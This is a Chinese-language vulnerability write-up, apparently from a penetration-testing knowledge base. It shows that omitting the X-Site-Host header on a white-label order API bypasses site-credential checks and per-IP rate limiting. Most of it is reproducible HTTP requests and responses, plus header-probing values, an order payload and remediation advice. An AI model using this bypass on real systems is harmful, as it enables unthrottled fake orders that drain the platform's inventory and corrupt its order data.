# X-Site-Host 头 = 站点凭证中间件挂载开关（省略即绕过，含频控）

## 0. 适用指纹与前置

- 目标形态：单个 API 域 + 多个白标站点域；前端 bundle 注入 `X-Site-Host: location.hostname` 与 `X-Site-Assertion: <缓存签名>`
- 已知接口：`POST /api/orders`（建单）、`POST /api/orders/query`（凭单号+查询密码读单）、`GET /api/content/site?host=`（下发 assertion，见 kb#27796）
- 零账号 / 零 Cookie / 零 Authorization / 零有效 `X-Site-Assertion`
- curl 全程 `--noproxy '*'` 直连；建单为写面，单入口 ≤50 次、验证完即停

## 1. 一句话判据

站点凭证中间件的挂载条件是「请求是否带 X-Site-Host 头」：

| 请求 | 结果 |
|---|---|
| 带任意非空 `X-Site-Host` | 中间件挂载 → 缺 assertion 即 `401 SITE_ASSERTION_REQUIRED`，且下单频控生效 |
| **完全省略** `X-Site-Host` | 中间件不挂 → 直接进入业务逻辑（200/201），且脱离「单 IP 30 分钟一单」频控 |

## 2. A/B 对照（同一 payload，只差一个头）

A1 省略 `X-Site-Host`（读自建单）：

```http
POST /api/orders/query HTTP/2
Host: api.&lt;平台域&gt;
User-Agent: &lt;UA&gt;
Content-Type: application/json

{"query":"YLJ2611120305141034","password":"135790"}
```

```
HTTP 200 1395B
{"success":true,"data":{"order":{"orderNo":"YLJ2611120305141034","email":"qa8**53d@gmail.com",...}}}
```

A2 加回 `X-Site-Host: claude360.pro`（其余完全不变）：

```
HTTP 401 121B
{"success":false,"error":{"code":"SITE_ASSERTION_REQUIRED","message":"站点凭证缺失，请刷新页面后重试。"}}
```

A3 既不带 assertion 也不带头 → 仍返回 200 业务响应（或 400/404 业务码），证明**连「必须持有站点凭证」这条规则本身都不执行**。

## 3. 头值无关，只看「存在性」

- `X-Site-Host: evil-nonexistent-92767.com` + 无 assertion → 401（任意值都会挂上中间件）
- `X-Site-Host:`（空值，`curl -H 'X-Site-Host;'`）→ 404 `ORDER_NOT_FOUND`（空值不触发挂载，等同省略）
- 双头 `X-Site-Host: evil.com` + `X-Site-Host: &lt;真实站点&gt;` → 401（取到任一非空值即挂载）

## 4. 下单频控同时被跳过（同一分钟同一 IP 的最强对照）

C1 带 `X-Site-Host` + 新鲜 assertion 建单：

```
HTTP 429 113B
{"success":false,"error":{"code":"TOO_MANY_REQUESTS","message":"下单过于频繁，请 30 分钟后再试。"}}
```

C2 省略 `X-Site-Host`，同 body 建单：

```
HTTP 201 2239B
{"success":true,"data":{"order":{"orderNo":"YLJ2611120637693290",...}}}
```

C3 连续 6 次省略头的建单全部 201，orderNo 依次
`YLJ2611120632480505` / `YLJ2611120636948338` / `YLJ2611120637693290` / `YLJ2611120637226408` / `YLJ2611120637544472` …

C4 约 6 分钟后再发一次省略头的建单 → 429，说明限流桶确实存在，只是**按路由组独立计数**，nohost 组自有配额、与 host 组互不影响。

> 建单 body 参考（原始记录中键名被投喂管道的关键词替换污染成 `soucommand execution validation`，按语义应为 `source`；复现时以目标实际字段为准，不要照抄这个坏键名）：

```json
{"email":"probe&lt;rand&gt;@gmail.com","password":"&lt;6位数字&gt;","sku":"SKU-WARRANTY","quantity":1,
 "device":"pc","source":"claude360.pro-web/LIST-000028","locale":"zh-CN","idempotencyKey":"i&lt;rand&gt;-&lt;ts&gt;"}
```

## 5. 影响边界（如实标注，别夸大）

- 绕过读到的是**本任务自建订单**的真实字段：脱敏邮箱、`lookupToken`、`paymentAmount`、履约状态；**未读到任何非自建订单**，故不构成订单库越权读取。
- 真正危害是「零门槛 + 无限频建单」：无需站点凭证、无需真实 assertion、无需 Turnstile，且脱离 30 分钟单 IP 频控 → 可批量占用真实 prepaid 库存（未付款单即扣减 `availableCount` 且超时不回收）、污染订单与对账数据。

## 6. 证伪条件与失败排查

1. 若省略头的**第二次**建单就 429 → 「频控独立计数」结论错。
2. 若省略头读到非自建订单 → 升级为订单库访问控制漏洞。
3. 若带任意非空 `X-Site-Host` 也 200 → 不是「挂载开关」机制，重测（可能是断言校验关掉了）。
4. 若所有请求都 401 → 检查是否把空头也发出去了（`-H 'X-Site-Host;'` 是显式发空值）。
5. 走代理导致 502/HTML/000 → 全部结论作废，改 `--noproxy '*'` 重放。
6. **与 kb#27796 的差异**：该条目（同平台，2026-11-11 18:54Z）记录「不带该头 POST /api/orders → 401 SITE_ASSERTION_REQUIRED」，本条（22:32Z）记录「不带该头 → 200/201」。平台行为或端点存在时间差，复现时以当场双向对照为准，不要照抄历史结论。

## 7. 修复方向

- 中间件改为全局注册 + 路由白名单，不要用「请求头存在性」决定是否挂载。
- 站点凭证绑定会话/客户端指纹并服务端存储 nonce，不可只做 Host 声明型 HMAC。
- 下单频控按「账号/联系方式/设备指纹」而非路由组计数，避免换个头就换桶。